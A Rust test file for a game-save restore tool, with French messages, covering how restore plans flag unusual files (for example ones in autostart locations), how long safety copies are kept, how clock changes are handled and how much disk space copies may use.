        "<xdgData>/systemd/user/x.service",
    ];
    for options in [
        RestoreOptions {
            retrieval: true,
            ..RestoreOptions::default()
        },
        RestoreOptions {
            steam_cloud: true,
            prune: true,
            guarded: true,
            ..RestoreOptions::default()
        },
    ] {
        let plan = fx.plan_with(game.clone(), fx.linux(), entries.clone(), Ok(false), options);
        let unusual: Vec<(&str, UnusualReason)> = plan.unusual.iter().map(|u| (u.path.as_str(), u.reason)).collect();
        let expected = [
            (suspicious[0], UnusualReason::OutsideSaves),
            (suspicious[1], UnusualReason::OutsideSaves),
            (suspicious[2], UnusualReason::Program),
        ];
        assert_eq!(unusual, expected, "{options:?}");
        assert_eq!(plan.blockers, [Blocker::UnusualFiles(3)], "{options:?}");
    }

    let manual = fx.plan(game.clone(), fx.linux(), entries.clone());
    assert!(
        manual.is_ready(),
        "restauration manuelle, après l'aperçu : {:?}",
        manual.blockers
    );

    game.save_locations = vec![location(home.clone(), &["*"])];
    let unattended = RestoreOptions {
        retrieval: true,
        ..RestoreOptions::default()
    };
    let plan = fx.plan_with(game, fx.linux(), entries.clone(), Ok(false), unattended);
    assert_eq!(
        plan.blockers,
        [Blocker::UnusualFiles(entries.len())],
        "seulement des racines partagées : tout est inhabituel"
    );

    let windows = fx.windows();
    let Host::Windows(dirs) = &windows else { unreachable!() };
    let mut game = self::game(&[]);
    game.save_locations = vec![SaveLocation {
        root: dirs.profile.clone(),
        pattern: vec!["appdata".into(), "ROAMING".into(), "*".into()],
        case_insensitive: true,
    }];
    let startup = entry(
        "<winAppData>/Microsoft/Windows/Start Menu/Programs/Startup/notes.txt",
        b"x",
    );
    let plan = fx.plan_with(game, windows.clone(), vec![startup], Ok(false), unattended);
    assert_eq!(plan.blockers, [Blocker::UnusualFiles(1)], "casse ignorée sous Windows");
}

fn aside_cause(until_ms: i64, taken: bool) -> SafetyCause {
    SafetyCause::SetAside {
        version_id: SnapshotId::generate(),
        version_seq: 4,
        aside_id: SnapshotId::generate(),
        aside_seq: 5,
        until_ms,
        taken,
    }
}

const DAY_MS: i64 = 86_400_000;

#[test]
fn set_aside_copies_are_kept_a_year_unless_taken_back() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    write(&save, b"reste");
    let items = [touched(&save, "<home>/Celeste/0.sav", b"tete")];
    let now = UnixMillis::now();
    let copy = |cause: SafetyCause| {
        let mut pending = safety::create(&fx.state, header(cause), &items).unwrap();
        pending.finish().unwrap();
        pending.dir
    };
    let kept = copy(aside_cause(now.0 + 365 * DAY_MS, false));
    let taken = copy(aside_cause(now.0 + 365 * DAY_MS, false));
    safety::mark_taken(&taken).unwrap();
    let plain = copy(restore_cause());
    let files = safety::aside_entries(&kept).unwrap();
    assert_eq!(files.len(), 1, "tous les fichiers trouvés et leur liste");
    assert_eq!(fs::read(&files[0].1).unwrap(), b"reste");
    assert_eq!(files[0].0.path.as_str(), "<home>/Celeste/0.sav");
    assert!(safety::aside_entries(&plain).is_none());

    for days in [1, 29] {
        let at = UnixMillis(now.0 + days * DAY_MS);
        assert_eq!(safety::purge_at(&fx.state, SAFETY_RETENTION, at), 0, "jour {days}");
    }
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, UnixMillis(now.0 + 31 * DAY_MS)),
        2,
        "après « Reprendre », la règle des 30 jours"
    );
    assert!(kept.exists() && !taken.exists() && !plain.exists());
    for days in [60, 200, 364] {
        let at = UnixMillis(now.0 + days * DAY_MS);
        assert_eq!(safety::purge_at(&fx.state, SAFETY_RETENTION, at), 0, "jour {days}");
        assert!(safety::aside_entries(&kept).is_some());
    }
    let year_after = UnixMillis(now.0 + 366 * DAY_MS);
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, year_after),
        0,
        "heure du serveur inconnue (changement de serveur) : jamais effacée"
    );
    fx.state.note_server_time(year_after).unwrap();
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, year_after),
        1,
        "un an au plus"
    );
    assert!(!kept.exists());

    let forgotten = copy(aside_cause(now.0 + 365 * DAY_MS, false));
    let other = copy(restore_cause());
    assert!(
        !safety::forget_copy(&other).unwrap(),
        "jamais une autre copie de sécurité"
    );
    assert!(other.exists());
    assert!(safety::forget_copy(&forgotten).unwrap());
    assert!(!forgotten.exists());
}

#[test]
fn a_clock_reset_never_purges_a_copy() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    write(&save, b"reste");
    let items = [touched(&save, "<home>/Celeste/0.sav", b"tete")];
    let reset = UnixMillis(5 * DAY_MS);
    let copy = |cause: SafetyCause| {
        let mut pending = safety::create(&fx.state, header(cause), &items).unwrap();
        pending.record.created_at_ms = reset;
        pending.finish().unwrap();
        pending.dir
    };
    let aside = copy(aside_cause(reset.0 + 365 * DAY_MS, false));
    let plain = copy(restore_cause());
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, UnixMillis(reset.0 + 400 * DAY_MS)),
        0,
        "horloge encore remise à zéro : rien n'est purgé"
    );
    let now = UnixMillis::now();
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, now),
        0,
        "horloge corrigée : une date de 1970 vaut la date du jour"
    );
    assert!(aside.exists() && plain.exists());
    let record = safety::read(&aside).unwrap();
    assert_eq!(record.created_at_ms, now);
    assert!(matches!(record.cause, SafetyCause::SetAside { until_ms, .. } if until_ms == now.0 + 365 * DAY_MS));
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, UnixMillis(now.0 + 31 * DAY_MS)),
        1
    );
    assert!(
        aside.exists() && !plain.exists(),
        "la copie de mise de côté garde son année"
    );
}

#[test]
fn a_clock_ahead_never_purges_a_set_aside_copy_before_the_server_time() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    write(&save, b"reste");
    let items = [touched(&save, "<home>/Celeste/0.sav", b"tete")];
    let now = UnixMillis::now();
    let mut pending = safety::create(&fx.state, header(aside_cause(now.0 + 365 * DAY_MS, false)), &items).unwrap();
    pending.finish().unwrap();
    let kept = pending.dir;
    assert!(
        kept.starts_with(fx.state.kept_root()),
        "hors du dossier que purgent les versions plus anciennes de l'app"
    );
    assert_eq!(
        safety::latest(&fx.state, &"steam:504230".parse().unwrap()).unwrap().0,
        kept
    );
    fx.state.note_server_time(now).unwrap();
    let two_years = UnixMillis(now.0 + 730 * DAY_MS);
    assert_eq!(
        safety::purge_at(&fx.state, SAFETY_RETENTION, two_years),
        0,
        "horloge en avance de deux ans"
    );
    assert!(kept.exists());
    fx.state.note_server_time(UnixMillis(now.0 + 366 * DAY_MS)).unwrap();
    assert_eq!(safety::purge_at(&fx.state, SAFETY_RETENTION, two_years), 1);
    assert!(!kept.exists());
}

#[test]
fn a_retrieval_never_writes_nor_removes_logs_and_device_settings() {
    let fx = Fixture::new();
    let save = fx.home().join("Jeu/0.sav");
    let log = fx.home().join("Jeu/Player.log");
    let settings = fx.home().join("Jeu/GameUserSettings.ini");
    write(&save, b"partie 1");
    write(&log, b"journal d'ici");
    write(&settings, b"1080p");
    let mut detected = game(&[
        ("<home>/Jeu/0.sav", &save),
        ("<home>/Jeu/GameUserSettings.ini", &settings),
    ]);
    detected.save_locations = vec![SaveLocation::dir(fx.home().join("Jeu"))];
    let input = PlanInput {
        game: detected,
        host: fx.linux(),
        version: summary(3),
        server_head: Some(summary(3)),
        entries: vec![
            entry("<home>/Jeu/0.sav", b"partie 2"),
            entry("<home>/Jeu/Player.log", b"journal d'ailleurs"),
        ],
        head_entries: None,
        known_head: Some(vec![
            entry("<home>/Jeu/0.sav", b"partie 1"),
            entry("<home>/Jeu/Player.log", b"journal d'ici"),
            entry("<home>/Jeu/GameUserSettings.ini", b"1080p"),
        ]),
        running: Ok(false),
        options: RestoreOptions {
            retrieval: true,
            ..RestoreOptions::default()
        },
        registry: RegistryAccess::system(),
    };
    let plan = plan::build(&fx.state, input).unwrap();
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    let written: Vec<&str> = plan
        .files
        .iter()
        .filter(|f| f.action != FileAction::Same)
        .map(|f| f.entry.path.file_name())
        .collect();
    assert_eq!(written, ["0.sav"]);
    assert!(plan.removals.is_empty(), "{:?}", plan.removals);
    assert!(plan.ignored.is_empty());
}

#[test]
fn a_manual_restore_writes_device_settings_only_where_missing() {
    let fx = Fixture::new();
    let settings = fx.home().join("Jeu/Saved/Config/GameUserSettings.ini");
    write(&settings, b"reglages d'ici");
    let detected = game(&[("<home>/Jeu/Saved/Config/GameUserSettings.ini", &settings)]);
    let plan = fx.plan(
        detected,
        fx.linux(),
        vec![
            entry("<home>/Jeu/Saved/Config/Engine.ini", b"moteur"),
            entry("<home>/Jeu/Saved/Config/GameUserSettings.ini", b"reglages d'ailleurs"),
            entry("<home>/Jeu/Saved/Logs/Jeu.log", b"journal"),
            entry("<home>/Jeu/Saved/SaveGames/0.sav", b"partie"),
        ],
    );
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    let actions: Vec<(&str, FileAction, bool)> = plan
        .files
        .iter()
        .map(|f| (f.entry.path.file_name(), f.action, f.target.is_some()))
        .collect();
    assert_eq!(
        actions,
        [
            ("Engine.ini", FileAction::Add, true),
            ("GameUserSettings.ini", FileAction::Same, true),
            ("Jeu.log", FileAction::Same, false),
            ("0.sav", FileAction::Add, true),
        ]
    );
}

#[test]
fn the_copy_of_a_set_aside_takes_at_most_a_tenth_of_the_free_space() {
    let dir = tempfile::tempdir().unwrap();
    let free = fs4::available_space(dir.path()).unwrap();
    // Marge : d'autres programmes écrivent sur ce disque pendant l'essai.
    assert!(super::fits_kept(dir.path(), free / 11));
    assert!(!super::fits_kept(dir.path(), free / 9));
    // Windows répond pour le disque, même si le dossier manque.
    if cfg!(unix) {
        assert!(
            !super::fits_kept(&dir.path().join("absent"), 0),
            "espace illisible : pas de copie"
        );
    }
}
